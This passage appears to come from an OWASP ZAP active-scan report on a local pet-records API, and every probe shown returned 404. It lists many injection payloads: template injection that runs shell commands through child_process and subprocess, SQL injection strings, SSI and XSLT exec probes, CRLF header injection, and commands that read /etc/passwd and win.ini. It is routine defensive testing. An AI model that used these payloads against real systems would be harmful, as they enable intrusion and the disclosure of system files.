  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any?\nSet-cookie: Tamper=be83d62e-b7fd-485c-90bc-f2b584a29f32")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any?\r\nSet-cookie: Tamper=be83d62e-b7fd-485c-90bc-f2b584a29f32")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any?\r\nSet-cookie: Tamper=be83d62e-b7fd-485c-90bc-f2b584a29f32\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any\nSet-cookie: Tamper=be83d62e-b7fd-485c-90bc-f2b584a29f32")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any\r\nSet-cookie: Tamper=be83d62e-b7fd-485c-90bc-f2b584a29f32")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any\r\nSet-cookie: Tamper=be83d62e-b7fd-485c-90bc-f2b584a29f32\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("lKYJHNyevuPKFUaoFxMJlHShvSRBICmJbQZjmphDWsgKmaSnLPAnRvMljnTTXMbVdbNPIFVtxuUnnfEQakvrFGiqPiSSwjTgJfYchlJftuqTHHIdQUJZnjIEOFAvMLUXEyTFBfLYIsWtdOmtRSIYsMAowLNichdbqIKOcaoEZPvHLUMfnxsQCoQIQxTnmCiYJRjHTiZauxrlaFvQbTjrkTkqavLNitCcbnvAQoudvtotQcXDElIkyMECiruLuCtrKSahxepFTmKXkJjkwitdxwRPSrZwxVRdQkGHEwOswbNFIPdQwfntLOexhVMGVNVHvDtLipgYQGwvMRxdXPlcNudHmVpfBEqBauiAJoPddqfMYHAWPaLCPCoUgqxUUcbTYOoXEkJWEuVrbaEiRsDSUZIxsrKOqMOEidiwDuGnrexEjDSfZWlLgQJSiOOyvDZWhdrohiPJvNmwAGeBOCgXGqdUqOGWBOpalevAnIKtXkofbBfqNsVejExNHlrITgv)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("response.write(858,307*10,073)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj 6375*9265 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj#set($x=7192*1148)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj#{3050*6972}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj${8170*3668}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj<%=9278*7178%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj<p th:text=\"${9331*2131}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{#3840*5136}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{3848*8672}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{@6937*4192}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{@math key=\"1376\" method=\"multiply\" operand=\"6717\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{4252*5839}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{46210|add:19640}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{=6490*6067}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{print \"3001\" \"1903\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
